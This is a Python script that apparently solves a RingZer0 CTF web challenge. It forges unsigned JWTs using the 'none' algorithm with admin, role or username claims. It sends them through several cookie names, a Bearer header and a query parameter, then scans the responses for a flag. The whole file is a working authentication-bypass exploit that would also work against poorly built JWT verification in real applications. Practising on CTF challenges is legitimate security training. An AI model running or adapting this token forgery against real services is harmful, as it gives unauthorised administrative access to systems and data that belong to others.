#!/usr/bin/env python3
import base64
import json
import re
import subprocess

URL = "http://challenges.ringzer0ctf.com:10307/index.php"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}:;,.@!?#$%^&*+=/\\|~`'\"()\[\]<>\-]+")


def b64url(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def make_token(payload, alg="none", signed=False):
    core = f"{b64url({'typ':'JWT','alg':alg})}.{b64url(payload)}"
    return core + (".x" if signed else ".")


def curl(args):
    cmd = ["curl", "-sS", "--max-time", "6", "-i", *args, URL]
    proc = subprocess.run(cmd, text=True, capture_output=True)
    return proc.returncode, proc.stdout, proc.stderr


def main():
    base_rc, base_out, base_err = curl([])
    body = base_out.split("\r\n\r\n", 1)[-1]
    print("BASE", base_rc, repr(body), base_err.strip(), flush=True)

    payloads = [
        {"admin": True},
        {"admin": "true"},
        {"username": "admin"},
        {"user": "admin", "admin": True},
        {"role": "admin"},
    ]
    transports = []
    for payload in payloads:
        jwt = make_token(payload)
        transports.extend([
            (f"cookie-jwt {payload}", ["-H", f"Cookie: jwt={jwt}"], jwt),
            (f"cookie-token {payload}", ["-H", f"Cookie: token={jwt}"], jwt),
            (f"cookie-auth {payload}", ["-H", f"Cookie: auth={jwt}"], jwt),
            (f"bearer {payload}", ["-H", f"Authorization: Bearer {jwt}"], jwt),
            (f"param-token {payload}", [URL + "?token=" + jwt], jwt),
        ])

    for label, args, jwt in transports:
        if args and args[-1].startswith("http://"):
            cmdargs = ["curl", "-sS", "--max-time", "6", "-i", *args]
            proc = subprocess.run(cmdargs, text=True, capture_output=True)
            rc, out, err = proc.returncode, proc.stdout, proc.stderr
        else:
            rc, out, err = curl(args)
        resp_body = out.split("\r\n\r\n", 1)[-1]
        flag = FLAG_RE.search(out)
        changed = resp_body != body
        print("TEST", label, "rc", rc, "changed", changed, "err", err.strip(), flush=True)
        if changed or flag:
            print("TOKEN", jwt, flush=True)
            print("RESP", out[:1500].replace("\r", ""), flush=True)
        if flag:
            print("FLAG", flag.group(0), flush=True)


if __name__ == "__main__":
    main()
